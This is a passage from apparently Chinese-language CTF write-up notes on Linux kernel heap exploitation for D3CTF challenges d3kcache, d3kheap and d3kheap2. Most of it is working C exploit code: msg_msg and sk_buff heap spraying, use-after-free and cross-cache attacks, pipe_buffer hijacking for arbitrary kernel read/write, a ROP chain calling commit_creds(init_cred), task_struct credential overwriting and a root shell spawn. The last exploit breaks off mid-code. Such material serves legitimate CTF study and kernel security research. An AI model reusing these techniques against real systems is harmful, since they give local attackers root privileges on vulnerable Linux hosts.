            kernel_offset = kernel_base - 0xffffffff81000000;
            printf("\033[32m\033[1m[+] Found kernel base: \033[0m0x%lx\n"
                   "\033[32m\033[1m[+] Kernel offset: \033[0m0x%lx\n", 
                   kernel_base, kernel_offset);
            break;
        }

        vmemmap_base -= 0x10000000;
    }
    binary_dump("buf:", buf, 0x100);
    printf("\033[32m\033[1m[+] vmemmap_base:\033[0m 0x%lx\n\n", vmemmap_base);
    getchar();
    /* now seeking for the task_struct in kernel memory */
    puts("[*] Seeking task_struct in memory...");

    prctl(PR_SET_NAME, "a1tea1tea1te");

    /**
     * For a machine with MEM less than 256M, we can simply get the:
     *      page_offset_base = heap_leak & 0xfffffffff0000000;
     * But that's not always accurate, espacially on a machine with MEM > 256M.
     * So we need to find another way to calculate the page_offset_base.
     * 
     * Luckily the task_struct::ptraced points to itself, so we can get the
     * page_offset_base by vmmemap and current task_struct as we know the page.
     * 
     * Note that the offset of different filed should be referred to your env.
     */
    for (int i = 0; 1; i++) {
        arbitrary_read_by_pipe((struct page*) (vmemmap_base + i * 0x40), buf);
    
        comm_addr = memmem(buf, 0xf00, "a1tea1tea1te", 12);
        //用pahole vmlinux -C task_struct来查看偏移
        if (comm_addr && (comm_addr[-2] > 0xffff888000000000) /* task->cred */
            && (comm_addr[-3] > 0xffff888000000000) /* task->real_cred */
            && (comm_addr[-57] > 0xffff888000000000) /* task->read_parent */
            && (comm_addr[-56] > 0xffff888000000000)) {  /* task->parent */

            printf("\033[32m\033[1m[+] i : \033[0m%d\n",i);
            
            /* task->read_parent */
            parent_task = comm_addr[-57];

            /* task_struct::ptraced */
            //2528是 task_struct::ptraced 相对于结构体开头的偏移，用pahole vmlinux -C task_struct来查看偏移
            current_task = comm_addr[-50] - 2528;

            page_offset_base = (comm_addr[-50]&0xfffffffffffff000) - i * 0x1000;
            page_offset_base &= 0xfffffffff0000000;

            printf("\033[32m\033[1m[+] Found task_struct on page: \033[0m%p\n",
                   (struct page*) (vmemmap_base + i * 0x40));
            printf("\033[32m\033[1m[+] page_offset_base: \033[0m0x%lx\n",
                   page_offset_base);
            printf("\033[34m\033[1m[*] current task_struct's addr: \033[0m"
                   "0x%lx\n\n", current_task);
            break;
        }
    }

}

/**
 * @brief find the init_task and copy something to current task_struct
*/
size_t direct_map_addr_to_page_addr(size_t direct_map_addr)
{
    size_t page_count;

    page_count = ((direct_map_addr & (~0xfff)) - page_offset_base) / 0x1000;
    
    return vmemmap_base + page_count * 0x40;
}

void privilege_escalation_by_task_overwrite(void)
{
    /* finding the init_task, the final parent of every task */
    puts("[*] Seeking for init_task...");

    for (;;) {
        size_t ptask_page_addr = direct_map_addr_to_page_addr(parent_task);

        tsk_buf = (size_t*) ((size_t) buf + (parent_task & 0xfff));

        arbitrary_read_by_pipe((struct page*) ptask_page_addr, buf);
        arbitrary_read_by_pipe((struct page*) (ptask_page_addr+0x40),&buf[512]);

        /* task_struct::real_parent */
        if (parent_task == tsk_buf[309]) {
            break;
        }

        parent_task = tsk_buf[309];
    }

    init_task = parent_task;
    init_cred = tsk_buf[363];
    init_nsproxy = tsk_buf[377];

    printf("\033[32m\033[1m[+] Found init_task: \033[0m0x%lx\n", init_task);
    printf("\033[32m\033[1m[+] Found init_cred: \033[0m0x%lx\n", init_cred);
    printf("\033[32m\033[1m[+] Found init_nsproxy:\033[0m0x%lx\n",init_nsproxy);

    /* now, changing the current task_struct to get the full root :) */
    puts("[*] Escalating ROOT privilege now...");

    current_task_page = direct_map_addr_to_page_addr(current_task);

    arbitrary_read_by_pipe((struct page*) current_task_page, buf);
    arbitrary_read_by_pipe((struct page*) (current_task_page+0x40), &buf[512]);

    tsk_buf = (size_t*) ((size_t) buf + (current_task & 0xfff));
    tsk_buf[363] = init_cred;
    tsk_buf[364] = init_cred;
    tsk_buf[377] = init_nsproxy;

    arbitrary_write_by_pipe((struct page*) current_task_page, buf, 0xff0);
    arbitrary_write_by_pipe((struct page*) (current_task_page+0x40),
                            &buf[512], 0xff0);

    puts("[+] Done.\n");
    puts("[*] checking for root...");

    get_root_shell();
}

int main(){

    save_status();
    bind_cpu(0);
    dev_fd = open("/dev/d3kcache", O_RDWR);
    if (dev_fd < 0) {
        err_exit("FAILED to open /dev/d3kcache!");
    }
    
    prepare_pgv_system();
    prepare_pgv_pages();
    corrupting_first_level_pipe_for_page_uaf();
    corrupting_second_level_pipe_for_pipe_uaf();
    building_self_writing_pipe();
    info_leaking_by_arbitrary_pipe();
    privilege_escalation_by_task_overwrite();
    trigger_control_flow_integrity_detection();
    return 0 ;
}
```





### D3ctf2022-d3kheap   (uaf)

*对于通用kmem_cache的uaf利用*



[官方writeup](https://arttnba3.cn/2022/03/08/CTF-0X06-D3CTF2022_D3KHEAP)

#### exp

```c
// gcc exploit.c -static -masm=intel -g -o exploit

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <sched.h>
#include <sys/prctl.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/mman.h>
#include <stdint.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <sys/socket.h>
#include <sys/syscall.h>

size_t commit_creds = 0;
size_t prepare_kernel_cred = 0;

size_t user_cs;
size_t user_ss;
size_t user_sp;
size_t user_rflags;

#define ERROR_MSG(msg)      "\033[31m\033[1m" msg "\033[0m"
#define KERNEL_BASE 0xffffffff81000000
#define KERNEL_DIRECT_PHYSMEM_MAP_BASE 0xffff888000000000
#define KERNEL_VMEMMAP_BASE 0xffffea0000000000
#define KASLR_GRANULARITY 0x10000000
#define KASLR_MASK (~(KASLR_GRANULARITY - 1))

/* 保存status*/
void save_status(void){
    __asm__(
        "mov user_cs,cs;"
        "mov user_ss,ss;"
        "mov user_sp,rsp;"
        "pushf;"
        "pop user_rflags;"
    );
    printf("\033[34m\033[1m[*] Status has been saved.\033[0m\n");
}

/*确认root权限，以及获得rootshell*/
void get_root_shell(void){
    if(getuid())
    {
        printf("\033[31m\033[1m[x] Failed to get the root!\033[0m\n");
        exit(-1);
    }
    printf("\033[32m\033[1m[+] Successful to get the root. Execve root shell now...\033[0m\n");
    system("/bin/sh");
}

/* to run the exp on the specific core only */
void bind_cpu(int core)
{
    cpu_set_t cpu_set;

    CPU_ZERO(&cpu_set);
    CPU_SET(core, &cpu_set);
    sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);
}

void err_exit(char *msg)
{
    printf("\033[31m\033[1m[x] Error at: \033[0m%s\n", msg);
    sleep(5);
    exit(EXIT_FAILURE);
}

void binary_dump(char *desc, void *addr, int len) {
    uint64_t *buf64 = (uint64_t *) addr;
    uint8_t *buf8 = (uint8_t *) addr;
    if (desc != NULL) {
        printf("\033[33m[*] %s:\n\033[0m", desc);
    }
    for (int i = 0; i < len / 8; i += 4) {
        printf("  %04x", i * 8);
        for (int j = 0; j < 4; j++) {
            i + j < len / 8 ? printf(" 0x%016lx", buf64[i + j]) : printf("                   ");
        }
        printf("   ");
        for (int j = 0; j < 32 && j + i * 8 < len; j++) {
            printf("%c", isprint(buf8[i * 8 + j]) ? buf8[i * 8 + j] : '.');
        }
        puts("");
    }
}


/*创造一个隔离的命名空间。
    NOTE: 该函数应该在非root权限下运行。
*/
void unshare_setup(void)
{
    char edit[0x100];
    int tmp_fd;

    unshare(CLONE_NEWNS | CLONE_NEWUSER | CLONE_NEWNET);

    tmp_fd = open("/proc/self/setgroups", O_WRONLY);
    write(tmp_fd, "deny", strlen("deny"));
    close(tmp_fd);

    tmp_fd = open("/proc/self/uid_map", O_WRONLY);
    snprintf(edit, sizeof(edit), "0 %d 1", getuid());
    write(tmp_fd, edit, strlen(edit));
    close(tmp_fd);

    tmp_fd = open("/proc/self/gid_map", O_WRONLY);
    snprintf(edit, sizeof(edit), "0 %d 1", getgid());
    write(tmp_fd, edit, strlen(edit));
    close(tmp_fd);
}

/*
** 题目接口  
*/

int dev_fd;

struct kheap_cmd {
    int cmd;
};

int kheap_alloc(){

    return  ioctl(dev_fd, 0x1234);
}

int kheap_free(){

    return ioctl(dev_fd, 0xdead);
}

/*
** 题目准备
*/

#define PRIMARY_MSG_SIZE 96
#define SECONDARY_MSG_SIZE 0x400

#define PRIMARY_MSG_TYPE    0x41
#define SECONDARY_MSG_TYPE  0x42
#define VICTIM_MSG_TYPE     0x1337
#define MSG_TAG     0xAAAAAAAA


struct list_head
{
    uint64_t    next;
    uint64_t    prev;
};

struct msg_msg
{
    struct list_head m_list;
    uint64_t    m_type;
    uint64_t    m_ts;
    uint64_t    next;
    uint64_t    security;
};

struct msg_msgseg
{
    uint64_t    next;
};

struct 
{
    long mtype;
    char mtext[PRIMARY_MSG_SIZE - sizeof(struct msg_msg)];
}primary_msg;

struct 
{
    long mtype;
    char mtext[SECONDARY_MSG_SIZE - sizeof(struct msg_msg)];
}secondary_msg;

struct
{
    long mtype;
    char mtext[0x1000 - sizeof(struct msg_msg) + 0x1000 - sizeof(struct msg_msgseg)];
} oob_msg;

struct pipe_buffer
{
    uint64_t    page;
    uint32_t    offset, len;
    uint64_t    ops;
    uint32_t    flags;
    uint32_t    padding;
    uint64_t    private;
};

struct pipe_buf_operations
{
    uint64_t    confirm;
    uint64_t    release;
    uint64_t    try_steal;
    uint64_t    get;
};

int readMsg(int msqid, void *msgp, size_t msgsz, long msgtyp)
{
    return msgrcv(msqid, msgp, msgsz - sizeof(long), msgtyp, 0);
}


int writeMsg(int msqid, void *msgp, size_t msgsz, long msgtyp)
{
    *(long*)msgp = msgtyp;
    return msgsnd(msqid, msgp, msgsz - sizeof(long), 0);
}

int peekMsg(int msqid, void *msgp, size_t msgsz, long msgtyp)
{
    return msgrcv(msqid, msgp, msgsz - sizeof(long), msgtyp, MSG_COPY | IPC_NOWAIT);
}

void buildMsg(struct msg_msg *msg, uint64_t m_list_next,
    uint64_t m_list_prev, uint64_t m_type, uint64_t m_ts, 
    uint64_t next, uint64_t security)
{
    msg->m_list.next = m_list_next;
    msg->m_list.prev = m_list_prev;
    msg->m_type = m_type;
    msg->m_ts = m_ts;
    msg->next = next;
    msg->security = security;
}


#define SOCKET_NUM 16
#define SK_BUFF_NUM 128
int spraySkBuff(int sk_socket[SOCKET_NUM][2], void *buf, size_t size)
{
    for (int i = 0; i < SOCKET_NUM; i++)
        for (int j = 0; j < SK_BUFF_NUM; j++)
        {
            // printf("[-] now %d, num %d\n", i, j);
            if (write(sk_socket[i][0], buf, size) < 0)
                return -1;
        }
    return 0;
}

int freeSkBuff(int sk_socket[SOCKET_NUM][2], void *buf, size_t size)
{
    for (int i = 0; i < SOCKET_NUM; i++)
        for (int j = 0; j < SK_BUFF_NUM; j++)
            if (read(sk_socket[i][1], buf, size) < 0)
                return -1;
    return 0;
}


#define MSG_QUEUE_NUM 4096
#define PIPE_NUM 256

#define PREPARE_KERNEL_CRED 0xffffffff810d2ac0
#define INIT_CRED 0xffffffff82c6d580
#define COMMIT_CREDS 0xffffffff810d25c0
#define SWAPGS_RESTORE_REGS_AND_RETURN_TO_USERMODE 0xffffffff81c00ff0
#define POP_RDI_RET 0xffffffff810938f0
#define ANON_PIPE_BUF_OPS 0xffffffff8203fe40
#define FREE_PIPE_INFO 0xffffffff81327570
#define POP_R14_POP_RBP_RET 0xffffffff81003364
#define PUSH_RSI_POP_RSP_POP_4VAL_RET 0xffffffff812dbede
#define CALL_RSI_PTR 0xffffffff8105acec

int         msqid[MSG_QUEUE_NUM];
char fake_secondary_msg[704];
int main(){
    save_status();
    bind_cpu(0);

    //建立多个socker对，方便接下来堆喷sk_buff
    int         sk_sockets[SOCKET_NUM][2];
    for (int i = 0; i < SOCKET_NUM; i++)
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sk_sockets[i]) < 0)
            err_exit("failed to create socket pair!");    

    dev_fd = open("/dev/d3kheap", O_RDONLY);

    puts("\n\033[34m\033[1m[*] Step.I spray msg_msg, construct overlapping object\033[0m");

    // build 4096 message queue
    for (int i = 0; i < MSG_QUEUE_NUM; i++)
    {
        if ((msqid[i] = msgget(IPC_PRIVATE, 0666 | IPC_CREAT)) < 0)
            err_exit("failed to create msg_queue!");
    }

    puts("[*] Spray primary and secondary msg_msg...");

    memset(&primary_msg, 0, sizeof(primary_msg));
    memset(&secondary_msg, 0, sizeof(secondary_msg));

    kheap_alloc();  //0xffff888005849000 
    
    for (int i = 0; i < MSG_QUEUE_NUM; i++)
    {
        *(int *)&primary_msg.mtext[0] = MSG_TAG;
        *(int *)&primary_msg.mtext[4] = i;
        if (writeMsg(msqid[i], &primary_msg, 
                sizeof(primary_msg), PRIMARY_MSG_TYPE) < 0)
            err_exit("failed to send primary msg!");

        *(int *)&secondary_msg.mtext[0] = MSG_TAG;
        *(int *)&secondary_msg.mtext[4] = i;
        if (writeMsg(msqid[i], &secondary_msg, 
                sizeof(secondary_msg), SECONDARY_MSG_TYPE) < 0)
            err_exit("failed to send secondary msg!");
        
        if (i == 1024)
            kheap_free();
    }

    puts("[*] pause0 !");
    getchar();

    /*
     * Step.II
     * construct UAF
     */
    puts("\n\033[34m\033[1m[*] Step.II construct UAF\033[0m");
    puts("[*] Trigger UAF...");
    kheap_free();

    puts("[*] spray sk_buff...");
    //fake_secondary_msg的大小是704的原因是sk_buff的数据尾部会带一个skb_shared_info,这个结构体的大小是320字节
    buildMsg((struct msg_msg *)fake_secondary_msg, 
            *(uint64_t*)"a1tea1t0", *(uint64_t*)"a1tea1t1", 
            *(uint64_t*)"a1tea1t2", SECONDARY_MSG_SIZE, 0, 0);

    if (spraySkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to spray sk_buff!");
    
    puts("[*] pause1 !");
    getchar();


    // find out the UAF queue
    int         victim_qid, real_qid;
    victim_qid = -1;
    for (int i = 0; i < MSG_QUEUE_NUM; i++)
    {
        /*
         * the msg_msg got changed, so we can't read out
         * but it tells us which one the victim is
        */
        if (peekMsg(msqid[i], &secondary_msg, sizeof(secondary_msg), 1) < 0)
        {
            printf("[+] victim qid: %d\n", i);
            victim_qid = i;
        }
    }
    if (victim_qid == -1)
        err_exit("failed to make the UAF in msg queue!");

    
    if (freeSkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to release sk_buff!");
    puts("\033[32m\033[1m[+] UAF construction complete!\033[0m");

    puts("[*] pause2 !");
    getchar();

    /*
    * Step.III
    * spray sk_buff to leak msg_msg addr
    * construct fake msg_msg to leak addr of UAF obj
    */
    puts("\n\033[34m\033[1m[*] Step.III spray sk_buff to leak kheap addr\033[0m");

    // spray sk_buff to construct fake msg_msg
    puts("[*] spray sk_buff...");
    buildMsg((struct msg_msg *)fake_secondary_msg, 
            *(uint64_t*)"a1tea1te", *(uint64_t*)"a1tea1te", 
            VICTIM_MSG_TYPE, 0x1000 - sizeof(struct msg_msg), 0, 0);
    if (spraySkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to spray sk_buff!");

    puts("[*] pause3 !");
    getchar();

    // use fake msg_msg to read OOB
    puts("[*] OOB read from victim msg_msg");
    if (peekMsg(msqid[victim_qid], &oob_msg, sizeof(oob_msg), 1) < 0)
        err_exit("failed to read victim msg!");

    binary_dump("oob_msg", &oob_msg.mtext[SECONDARY_MSG_SIZE], 0x400);
    if (*(int *)&oob_msg.mtext[SECONDARY_MSG_SIZE] != MSG_TAG)
        err_exit("failed to rehit the UAF object!");

    //nearby_msg:  0xffff8880058a7000 —▸ 0xffff88800586b0c0 —▸ 0xffff888005862de0 ◂— 0xffff8880058a7000
    struct msg_msg  *nearby_msg;
    nearby_msg = (struct msg_msg*) 
            &oob_msg.mtext[(SECONDARY_MSG_SIZE) - sizeof(struct msg_msg)];
    printf("\033[32m\033[1m[+] addr of primary msg of msg nearby victim: \033[0m%llx\n", 
            nearby_msg->m_list.prev);

    /*
    **释放并且重新喷射sk_buff来构造假的msg_msg
    **以至于可以主msg_msg进行任意读取
    */
    puts("[*] Re-spray sk_buff to construct fake msg_msg...");

    if (freeSkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to release sk_buff!");

    buildMsg((struct msg_msg *)fake_secondary_msg, 
            *(uint64_t*)"a1tea1te", *(uint64_t*)"a1tea1te", 
            VICTIM_MSG_TYPE, sizeof(oob_msg.mtext), 
            nearby_msg->m_list.prev - 8, 0);        
    
    if (spraySkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to spray sk_buff!");
    
    puts("[*] pause4 !");
    getchar();


    puts("[*] arbitrary read on primary msg of msg nearby victim");
    if (peekMsg(msqid[victim_qid], &oob_msg, sizeof(oob_msg), 1) < 0)
        err_exit("failed to read victim msg!");
    
    if (*(int *)&oob_msg.mtext[0x1000] != MSG_TAG)
        err_exit("failed to rehit the UAF object!");
    binary_dump("oob_msg", &oob_msg.mtext[0x1000-48], 0x100);

    struct msg_msg  *nearby_msg_prim;    
    uint64_t    victim_addr;
    nearby_msg_prim = (struct msg_msg*) 
            &oob_msg.mtext[0x1000 - sizeof(struct msg_msg)];
    victim_addr = nearby_msg_prim->m_list.next - 0x400;
    
    printf("\033[32m\033[1m[+] addr of msg next to victim: \033[0m%llx\n", 
            nearby_msg_prim->m_list.next);
    printf("\033[32m\033[1m[+] addr of msg UAF object: \033[0m%llx\n", victim_addr);
    
    puts("[*] pause5 !");
    getchar();

    /*
     * Step.IV
     * fix the header of UAF obj and release it
     * spray pipe_buffer and leak the kernel base
     */
    puts("\n\033[34m\033[1m[*] Step.IV spray pipe_buffer to leak kernel base\033[0m");
    
    // re-construct the msg_msg to fix it
    puts("[*] fixing the UAF obj as a msg_msg...");
    if (freeSkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to release sk_buff!");    
    memset(fake_secondary_msg, 0, sizeof(fake_secondary_msg));
            buildMsg((struct msg_msg *)fake_secondary_msg, 
            victim_addr + 0x800, victim_addr + 0x800, // a valid kheap addr is valid
            VICTIM_MSG_TYPE, SECONDARY_MSG_SIZE - sizeof(struct msg_msg), 
            0, 0);
    if (spraySkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to spray sk_buff!");
    
    puts("[*] pause6 !");
    getchar();    

    // release UAF obj as secondary msg
    puts("[*] release UAF obj in message queue...");
    if (readMsg(msqid[victim_qid], &secondary_msg, 
                sizeof(secondary_msg), VICTIM_MSG_TYPE) < 0)
        err_exit("failed to receive secondary msg!");
        
    puts("[*] pause7 !");
    getchar();    

    // spray pipe_buffer
    puts("[*] spray pipe_buffer...");
    int         pipe_fd[PIPE_NUM][2];
    for (int i = 0; i < PIPE_NUM; i++)
    {
        if (pipe(pipe_fd[i]) < 0)
            err_exit("failed to create pipe!");
        
        // write something to activate it
        if (write(pipe_fd[i][1], "arttnba3", 8) < 0)
            err_exit("failed to write the pipe!");
    }

    // release the sk_buff to read pipe_buffer, leak kernel base
    puts("[*] release sk_buff to read pipe_buffer...");
    struct pipe_buffer *pipe_buf_ptr;
    uint64_t    kernel_base;
    uint64_t    kernel_offset;
    pipe_buf_ptr = (struct pipe_buffer *) &fake_secondary_msg;
    for (int i = 0; i < SOCKET_NUM; i++)
    {
        for (int j = 0; j < SK_BUFF_NUM; j++)
        {
            if (read(sk_sockets[i][1], &fake_secondary_msg, 
                    sizeof(fake_secondary_msg)) < 0)
                err_exit("failed to release sk_buff!");
            
            if (pipe_buf_ptr->ops > 0xffffffff81000000)
            {
                printf("\033[32m\033[1m[+] got anon_pipe_buf_ops: \033[0m%llx\n", 
                        pipe_buf_ptr->ops);
                kernel_offset = pipe_buf_ptr->ops - ANON_PIPE_BUF_OPS;
                kernel_base = 0xffffffff81000000 + kernel_offset;
            }
        }
    }
    printf("\033[32m\033[1m[+] kernel base: \033[0m%llx \033[32m\033[1moffset: \033[0m%llx\n", 
            kernel_base, kernel_offset);

    puts("[*] pause8 !");
    getchar();    

    /*
     * Step.V
     * hijack the ops of pipe_buffer
     * free all pipe to trigger fake ptr
     * so that we hijack the RIP
     * construct a ROP on pipe_buffer
     */
    puts("\n\033[34m\033[1m[*] Step.V hijack the ops of pipe_buffer, gain root privilege\033[0m");

    puts("[*] pre-construct data in userspace...");
    struct pipe_buf_operations *ops_ptr;
    int rop_idx;
    uint64_t *rop_chain;

    pipe_buf_ptr = (struct pipe_buffer *) fake_secondary_msg;
    pipe_buf_ptr->page = *(uint64_t*) "a1tea1te";
    pipe_buf_ptr->ops = victim_addr + 0x100;

    ops_ptr = (struct pipe_buf_operations *) &fake_secondary_msg[0x100];
    ops_ptr->release = PUSH_RSI_POP_RSP_POP_4VAL_RET + kernel_offset;

    rop_idx = 0;
    rop_chain = (uint64_t*) &fake_secondary_msg[0x20];
    rop_chain[rop_idx++] = kernel_offset + POP_RDI_RET;
    rop_chain[rop_idx++] = kernel_offset + INIT_CRED;
    rop_chain[rop_idx++] = kernel_offset + COMMIT_CREDS;
    rop_chain[rop_idx++] = kernel_offset + SWAPGS_RESTORE_REGS_AND_RETURN_TO_USERMODE + 22;
    rop_chain[rop_idx++] = *(uint64_t*) "a1tea1te";
    rop_chain[rop_idx++] = *(uint64_t*) "a1tea1te";
    rop_chain[rop_idx++] = get_root_shell;
    rop_chain[rop_idx++] = user_cs;
    rop_chain[rop_idx++] = user_rflags;
    rop_chain[rop_idx++] = user_sp;
    rop_chain[rop_idx++] = user_ss;

    puts("[*] spray sk_buff to hijack pipe_buffer...");
    if (spraySkBuff(sk_sockets, fake_secondary_msg, 
            sizeof(fake_secondary_msg)) < 0)
        err_exit("failed to spray sk_buff!");
    
    // for gdb attach only
    printf("[*] gadget: %p\n", kernel_offset + PUSH_RSI_POP_RSP_POP_4VAL_RET);
    printf("[*] free_pipe_info: %p\n", kernel_offset + FREE_PIPE_INFO);
    sleep(5);

    for (int i = 0; i < PIPE_NUM; i++)
    {
        close(pipe_fd[i][0]);
        close(pipe_fd[i][1]);
    }
    return 0;
}
```







### D3CTF2025-d3kheap2

#### 题目分析：

```c
static long d3kheap2_ioctl(struct file*filp, unsigned int cmd, unsigned long arg)
{
    struct d3kheap2_ureq ureq;
    long res = 0;

    spin_lock(&d3kheap2_globl_lock);

    if (copy_from_user(&ureq, (void*) arg, sizeof(ureq))) {
        logger_error("Unable to copy request from userland!\n");
        res = -EFAULT;
        goto out;
    }

    if (ureq.idx >= D3KHEAP2_BUF_NR) {
        logger_error("Got invalid request from userland!\n");
        res = -EINVAL;
        goto out;
    }

    switch (cmd) {
    case D3KHEAP2_OBJ_ALLOC:
        if (d3kheap2_bufs[ureq.idx].buffer) {
            logger_error(
                "Expected slot [%d] has already been occupied!\n",
                ureq.idx
            );
            res = -EPERM;
            break;
        }

        d3kheap2_bufs[ureq.idx].buffer = kmem_cache_alloc(
            d3kheap2_cachep,
            GFP_KERNEL | __GFP_ZERO
        );
        if (!d3kheap2_bufs[ureq.idx].buffer) {
            logger_error("Failed to alloc new buffer on expected slot!\n");
            res = -ENOMEM;
            break;
        }

        /* vulnerability here */
        atomic_set(&d3kheap2_bufs[ureq.idx].ref_count, 1);
        atomic_inc(&d3kheap2_bufs[ureq.idx].ref_count);

        logger_info(
            "Successfully allocate new buffer for slot [%d].\n",
            ureq.idx
        );

        break;
    case D3KHEAP2_OBJ_FREE:
        if (!d3kheap2_bufs[ureq.idx].buffer) {
            logger_error(
                "Expected slot [%d] had not been allocated!\n",
                ureq.idx
            );
            res = -EPERM;
            break;
        }

        if (atomic_read(&d3kheap2_bufs[ureq.idx].ref_count) <= 0) {
            logger_error("You're not allowed to free a free slot!");
            res = -EPERM;
            break;
        }

        atomic_dec(&d3kheap2_bufs[ureq.idx].ref_count);
        kmem_cache_free(d3kheap2_cachep, d3kheap2_bufs[ureq.idx].buffer);

        logger_info(
            "Successfully free existed buffer on slot [%d].\n",
            ureq.idx
        );

        break;
    case D3KHEAP2_OBJ_EDIT:
        logger_error(
            "🕊🕊🕊 This function hadn't been completed yet bcuz I'm a pigeon!\n"
        );
        break;
    case D3KHEAP2_OBJ_SHOW:
        logger_error(
            "🕊🕊🕊 This function hadn't been completed yet bcuz I'm a pigeon!\n"
        );
        break;
    default:
        logger_error("Got invalid request from userland!\n");
        res = -EINVAL;
        break;
    }

out:
    spin_unlock(&d3kheap2_globl_lock);

    return res;
}
```

目给了一个内核模块 `d3kheap2.ko` ，其只有一个有用的核心函数 `d3kheap2_ioctl()` ，核心功能只有从独立的 kmem_cache `d3kheap2_cache` 当中进行对象分配，漏洞点在于对内核对象的引用计数的初始化错误导致能够将一个对象释放两次，也就是一个uaf。







#### EXPLOITATION

因为模块对象在独立的 `kmem_cache`，所以理所当然使用 cross-cache attack



利用思路：

构造 `msg_seg` 和 `pipe_buffer` 共用一个 `vuln object`，这样我们就能通过反复 alloc/free msg_msg，从而修改 pipe_buffer 的结构体，从而能实现任意地址读写原理。

最后通过 `prctl` 命名当前 `task_struct`，然后利用任意地址读，进行内存搜索直到找到 `current->task_struct` ，然后修改 pid ，gid



利用步骤：

- 先修改文件描述符的最大值，防止出现文件描述符不够，导致无法大量堆喷

  ```c
  #include <sys/time.h>
  #include <sys/resource.h>
  
  int main(){
      ...
      struct rlimit rl;
  
      rl.rlim_cur = 4096;
      rl.rlim_max = 4096;
      if(setrlimit(RLIMIT_NOFILE, &rl)<0){
          log_error("setrlimit failed!\n");
      }
      ...
  }
  
  ```

- 创建 `msgqid`，至少需要三个，第一个用来堆喷大小为 0x1000 - 0x30 的 `msg_msg` 结构体，方便接下来申请 `msg_seg` 时，能释放掉当前 msg_msg，让 msg_seg 前的 struct msg_msg 能申请到这，防止影响后面的页布局。第二个和第三个则用来构造两个 `msg_seg` 的重叠。

- 堆喷 `pipe_buffer` ，方便后面用 `fcntl` 重新申请。并且在堆喷 `vuln object` 前堆喷 `pipe_buffer` 也是为了防止影响后面的堆布局

- 然后堆喷 `vuln object` 

- 按照 单号slab/双号slab 来分次释放，每次释放之后都申请 0x1000-0x30+ 0x800(object_size) - 0x8 的msg_msg，`0x1000-0x30` 就是 msg_msg 的大小， `0x800(object_size) - 0x8` 就是 msg_seg 的大小。这时候就会出现 `msg_seg` 占用 `vuln_object`

- 然后再次释放 `vuln object` ，然后用第三个 msgqid 来再次申请 0x1000-0x30+ 0x800(object_size) - 0x8 的msg_msg，此时就会出现两个 `msg_seg` 占用同一个 `vuln object` 的情况。并且此时能获得两个 msg_seg 对应的 msgqid

- 释放掉两个 msg_seg，然后用 `fcntl` 将 pipe_buffer 申请到这俩 msg_seg。
- 释放掉其中一个 pipe，并重新申请 pipe 获得 atk_pipe
- 释放掉另一个pipe，并申请 msg_msg ，获得 atk_msqid
- 此时就能利用读写原理进行内存搜索



````c

#define _GNU_SOURCE
//#include<a1te.h>
#include<stdio.h>
#include<sys/types.h>
#include<sys/stat.h>
#include<fcntl.h>
#include<stdint.h>
#include<sys/ipc.h>
#include <sys/msg.h>
#include <sys/types.h>
#include <sched.h>


#include <sys/prctl.h>
#define CMD_FREE 0x74747261
#define CMD_ALLOC 0x3361626E


//setrlimit
#include <sys/time.h>
#include <sys/resource.h>

#define SUCCESS_MSG(msg)    "\033[32m\033[1m" msg "\033[0m"
#define INFO_MSG(msg)       "\033[34m\033[1m" msg "\033[0m"
#define ERROR_MSG(msg)      "\033[31m\033[1m" msg "\033[0m"

#define log_success(msg)    puts(SUCCESS_MSG(msg))
#define log_info(msg)       puts(INFO_MSG(msg))
#define log_error(msg)      puts(ERROR_MSG(msg))

#define MSG_TYPE_BASE 0x3361626e74747261
#define KASLR_GRANULARITY 0x10000000
#define KASLR_MASK (~(KASLR_GRANULARITY - 1))

size_t kernel_base;
size_t vmemmap_base;

void bind_core(int core)
{
    cpu_set_t cpu_set;

    CPU_ZERO(&cpu_set);
    CPU_SET(core, &cpu_set);
    sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);

    printf("\033[34m\033[1m[*] Process binded to core \033[0m%d\n", core);
}



int fd;
size_t buf[0x1000];

struct req_t{
    uint64_t idx;
}typedef req_t;
req_t req;
int kalloc(uint64_t index){

    req.idx =index;
    return ioctl(fd, CMD_ALLOC, &req);
}

int kfree(int index){
    req.idx =index;
    return ioctl(fd, CMD_FREE, &req);
}


int debug(char *buf){
    printf("debug for %s",buf);
    getchar();
}


#define OBJS_SIZE 0x800
#define MSG_HEAD_SIZE 0x30
#define OBJS_NUM 0x100
#define KMALLOC_2K_OBJ_PER_SLUB 16
#define MSGSEG_SIZE 0x1000-MSG_HEAD_SIZE+OBJS_SIZE-8
#define PIPE_SPRAY_NR 0x180


/*
    msg_msg define
*/

/* it cannot be big because the system limits that */
#define MSG_SPRAY_NR 2

struct Msgbuf{
    long mtype;
    char mtext[0x1000];

};

struct list_head {
    uint64_t    next;
    uint64_t    prev;
};


struct msg_msg {
    struct list_head m_list;
    uint64_t    m_type;
    uint64_t    m_ts;
    uint64_t    next;
    uint64_t    security;
};

struct msg_msgseg {
    uint64_t    next;
};

size_t msg_buf[0x1000];

#define  MAX_MSQID 0x400
int vuln_msqid[MAX_MSQID];
int reclaim_msqid[MAX_MSQID];
int evil_msqid[MAX_MSQID];
int atk_msqid;
int atk_pipe[2];
int pipe_fd[0x200][2];
uint32_t uid ,gid;

int get_msg_queue(){
    return msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
}

int read_msg(int msqid, void *msgp,size_t msgsz,long msgtyp){
    return msgrcv(msqid, msgp, msgsz, msgtyp, 0);
}


int write_msg(int msqid, void *msgp, size_t msgsz, long msgtyp){
